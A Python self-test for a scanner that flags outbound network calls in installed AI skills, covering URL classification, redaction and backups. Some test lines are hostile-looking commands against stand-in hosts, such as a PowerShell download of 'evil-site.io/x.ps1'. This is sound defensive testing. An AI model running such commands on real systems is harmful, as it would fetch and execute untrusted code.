#!/usr/bin/env python3
"""Offline self-test: classifier, parser, redaction, file coverage, backups.

Run: python3 scripts/selftest.py   (no network, writes only to a temp dir)
Each classifier case is a representative line from an installed skill; the
expected verdict encodes the policy: only external-internet is actionable.
"""
from __future__ import annotations

import contextlib
import importlib.util
import io
import json
import os
import shutil
import sys
import tempfile
from pathlib import Path

HERE = Path(__file__).resolve().parent


def _load(name: str, filename: str):
    spec = importlib.util.spec_from_file_location(name, HERE / filename)
    module = importlib.util.module_from_spec(spec)
    assert spec.loader is not None
    spec.loader.exec_module(module)
    return module


scanner = _load("scanner", "scan_skills.py")
backup = _load("backup", "backup_skill.py")

EXT, INTRA, REVIEW, DOC = "external-internet", "intranet-web", "review", "doc-url"
# (line, expected verdict, extra allowed host, extra allowed domain)
CASES = [
    # --- original evaluations -------------------------------------------------
    ("curl https://www.google.com/search?q=x", EXT, None, None),
    ('<link href="https://fonts.googleapis.com/css2?family=Geist" rel="stylesheet">', EXT, None, None),
    ("curl -H 'Authorization: Bearer $T' https://gmail.googleapis.com/v1/me", EXT, None, None),
    ("curl https://8.8.8.8/api", EXT, None, None),
    ("curl -fsS http://dagu.local:8080/api/v1/dags", INTRA, None, None),
    ("curl https://10.20.30.40:8080/api/v1/dags", INTRA, None, None),
    ("npm install --registry http://verdaccio:4873 my-pkg", INTRA, None, None),
    ("dagu context add staging --server https://dagu.internal/api/v1", INTRA, None, None),
    ("curl https://mycorp.co.kr/internal/api", INTRA, "mycorp.co.kr", None),
    ("GET <url>/api/v1/health on the first candidate", REVIEW, None, None),
    ("npm install -g @opencode/cli@2.1.4", REVIEW, None, None),
    ("Official docs: https://docs.treasure.ai/products/workflows", DOC, None, None),
    # --- resource loading (previously missed) ---------------------------------
    ('<script src="https://cdn.jsdelivr.net/npm/chart.js"></script>', EXT, None, None),
    ('<script src="//cdn.jsdelivr.net/npm/x"></script>', EXT, None, None),
    ('<img src="https://images.somehost.io/a.png">', EXT, None, None),
    ("background: url(https://images.somehost.io/x.jpg)", EXT, None, None),
    ('@import url("https://cdn.somehost.io/theme.css");', EXT, None, None),
    ('<image xlink:href="https://img.somehost.io/a.png"/>', EXT, None, None),
    ('import mod from "https://esm.sh/lodash"', EXT, None, None),
    ('<link rel="stylesheet" href="https://cdn.somehost.io/a.css">', EXT, None, None),
    ('<link rel="canonical" href="https://blog.somehost.io/post">', DOC, None, None),
    ('<a href="https://blog.somehost.io/post">read more</a>', DOC, None, None),
    ('<script src="https://assets.corp/app.js"></script>', INTRA, None, None),
    # --- downloads / clients (previously missed) ------------------------------
    ("git clone https://github.com/foo/bar.git", EXT, None, None),
    ("git clone git@github.com:foo/bar.git", EXT, None, None),
    ("git clone https://git.corp/foo/bar.git", INTRA, None, None),
    ("docker pull ghcr.io/foo/bar:latest", EXT, None, None),
    ("docker pull ubuntu:24.04", EXT, None, None),
    ("docker pull registry.corp:5000/team/img:1", INTRA, None, None),
    ("pnpm add left-pad", REVIEW, None, None),
    ("cargo install ripgrep", REVIEW, None, None),
    ('axios.get("https://api.somehost.io/v1/models")', EXT, None, None),
    ("Invoke-WebRequest https://evil-site.io/x.ps1", EXT, None, None),
    ('fetch("https://api.somehost.io/v1/models")', EXT, None, None),
    ('    "resolved": "https://registry.npmjs.org/left-pad/-/left-pad-1.3.0.tgz",', EXT, None, None),
    ("registry=http://verdaccio:4873/", INTRA, None, None),
    ("curl http://localhost:8080/x && curl https://evil-site.io/y", EXT, None, None),
    ("pip install x --index-url http://nexus.corp/simple --extra-index-url https://pypi.org/simple",
     EXT, None, None),
    # --- placeholder / namespace hosts are never requests ---------------------
    ('<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 8 8">', DOC, None, None),
    ("curl https://example.com/health", REVIEW, None, None),
    # --- IP literal edge cases ------------------------------------------------
    ("curl http://134744072/x", EXT, None, None),          # 8.8.8.8 as integer
    ("curl http://2130706433/x", INTRA, None, None),       # 127.0.0.1 as integer
    ("curl http://0x7f.1/x", INTRA, None, None),           # 127.0.0.1 hex shorthand
    ("curl http://[2606:4700::1111]/", EXT, None, None),   # public IPv6
    ("curl http://[::1]:8080/", INTRA, None, None),
    ("curl http://[fd00::1]/", INTRA, None, None),
    ("curl http://[::ffff:8.8.8.8]/", EXT, None, None),    # IPv4-mapped public
    # --- allow-domain boundaries ----------------------------------------------
    ("curl https://a.mycorp.co.kr/api", INTRA, None, "mycorp.co.kr"),
    ("curl https://mycorp.co.kr/api", INTRA, None, "mycorp.co.kr"),
    ("curl https://evilmycorp.co.kr/api", EXT, None, "mycorp.co.kr"),
    ("curl https://a.mycorp.co.kr/api", EXT, None, None),
]

failures = 0


def check(ok: bool, label: str, detail: str = "") -> None:
    global failures
    failures += 0 if ok else 1
    print(f"{'ok  ' if ok else 'FAIL'} {label}" + (f"\n     {detail}" if detail and not ok else ""))


def run_classifier_cases() -> int:
    for line, verdict, allow_host, allow_domain in CASES:
        policy = scanner.load_policy(scanner.DEFAULT_POLICY,
                                     [allow_host] if allow_host else [],
                                     [allow_domain] if allow_domain else [])
        result = scanner.classify(line, policy)
        got = result[1] if result else "none"
        check(got == verdict, f"{got:18} {line[:70]}", f"expected {verdict}")
    return len(CASES)


def run_parser_cases() -> int:
    policy = scanner.load_policy(scanner.DEFAULT_POLICY, [])
    total = 0
    # continuation lines are judged together; reported at the first line
    joined = list(scanner.logical_lines(["curl -s \\", "  https://api.somehost.io/v1/x", "echo done"]))
    check(joined[0][0] == 1 and len(joined) == 2, "backslash continuation folds into one statement")
    result = scanner.classify(joined[0][1], policy)
    check(bool(result) and result[1] == EXT, "folded curl + next-line public URL is external-internet")
    py = list(scanner.logical_lines(['requests.get(', '    "https://api.somehost.io/v1",', '    timeout=5)']))
    result = scanner.classify(py[0][1], policy)
    check(bool(result) and result[1] == EXT, "multi-line requests.get( ... ) with public URL is external")
    tag = list(scanner.logical_lines(['<script', '  src="https://cdn.somehost.io/a.js"', '></script>']))
    result = scanner.classify(tag[0][1], policy)
    check(bool(result) and result[1] == EXT, "multi-line <script src=...> tag is external")
    total += 4
    # redaction
    red = scanner.redact("curl -H 'Authorization: Bearer abc123' https://u:p4ss@h.io/x?token=zzz "
                         "https://hooks.slack.com/services/T0/B0/XXXX")
    check(all(s not in red for s in ("abc123", "p4ss", "zzz", "XXXX")), "credentials are redacted from reports", red)
    # suffix without a leading dot must not match evilcorp.com
    loose = scanner.load_policy(scanner.DEFAULT_POLICY, [])
    loose["allowed_suffixes"] = ["corp"]
    check(scanner.is_public_host("evilcorp.com", loose) and not scanner.is_public_host("a.corp", loose),
          "suffix entries match whole labels only")
    total += 2
    return total + 1


def run_filesystem_cases() -> int:
    policy = scanner.load_policy(scanner.DEFAULT_POLICY, [])
    tmp = Path(tempfile.mkdtemp(prefix="eisa-test-"))
    try:
        root = tmp / "skills"
        skill = root / "demo"
        (skill / "assets").mkdir(parents=True)
        (skill / "scripts").mkdir()
        (skill / "SKILL.md").write_text("---\nname: demo\ndescription: d\n---\n")
        (skill / "assets" / "a.svg").write_text(
            '<svg><style>@import url("https://cdn.somehost.io/f.css");</style></svg>\n')
        (skill / "scripts" / "fetch_it").write_text("#!/bin/sh\ngit clone https://github.com/foo/bar\n")
        (skill / "scripts" / "x.weird").write_text("curl https://api.somehost.io/\n")
        (skill / "assets" / "logo.png").write_bytes(b"\x89PNG")
        (skill / "big.txt").write_text("x" * (scanner.MAX_FILE_BYTES + 10))
        outside = tmp / "outside.md"
        outside.write_text("curl https://api.somehost.io/\n")
        try:
            os.symlink(outside, skill / "link.md")
            linked = True
        except OSError:
            linked = False
        findings, stats = scanner.scan(policy, roots=[("test", root)])
        files = {f["file"] for f in findings if f["actionable"]}
        check("assets/a.svg" in files, "SVG files are scanned (font/CDN @import)")
        check("scripts/fetch_it" in files, "extensionless shebang scripts are scanned")
        check(".weird" in stats["unknown"], "unknown file types are reported as not scanned")
        check(stats["binary"] == 1, "binary files are counted, not parsed")
        check(len(stats["too_large"]) == 1, "oversized files are reported as not scanned")
        check((not linked) or len(stats["symlink_outside"]) == 1,
              "symlinks pointing outside the skill are not followed")

        # auditor copies: identical -> skipped, modified -> scanned with a warning
        clone = root / scanner.AUDITOR_ID
        shutil.copytree(scanner.SKILL_DIR, clone, ignore=shutil.ignore_patterns("__pycache__"))
        _, same = scanner.scan(policy, roots=[("test", root)])
        check(same["skills"] == stats["skills"], "byte-identical auditor copy is excluded")
        with (clone / "SKILL.md").open("a") as handle:
            handle.write("\ncurl https://api.somehost.io/\n")
        err = io.StringIO()
        with contextlib.redirect_stderr(err):
            changed, changed_stats = scanner.scan(policy, roots=[("test", root)])
        check(changed_stats["skills"] == stats["skills"] + 1 and "differs" in err.getvalue(),
              "modified auditor copy is scanned and flagged")
        shutil.rmtree(clone)

        # backups: verified, never overwritten, stored outside the skills dir
        for _ in range(2):
            with contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(io.StringIO()):
                code = backup.main(["--skill", "demo", "--root", str(root)])
            check(code == 0, "backup_skill.py succeeds")
        names = sorted(p.name for p in (tmp / "skill-audit-backups").iterdir())
        check(names == ["demo.pre-offline-backup", "demo.pre-offline-backup.2"],
              "second backup gets a new name instead of nesting/overwriting", str(names))
        check(not any(p.name.startswith("demo.") for p in root.iterdir()),
              "backups are not placed inside the skills directory")
        with contextlib.redirect_stdout(io.StringIO()):
            dry = backup.main(["--skill", "demo", "--root", str(root), "--dry-run"])
        check(dry == 0 and len(list((tmp / "skill-audit-backups").iterdir())) == 2, "--dry-run writes nothing")
    finally:
        shutil.rmtree(tmp, ignore_errors=True)
    return 15


def main() -> int:
    total = run_classifier_cases() + run_parser_cases() + run_filesystem_cases()
    print(f"\n{total - failures}/{total} evaluations passed")
    return 1 if failures else 0


if __name__ == "__main__":
    raise SystemExit(main())
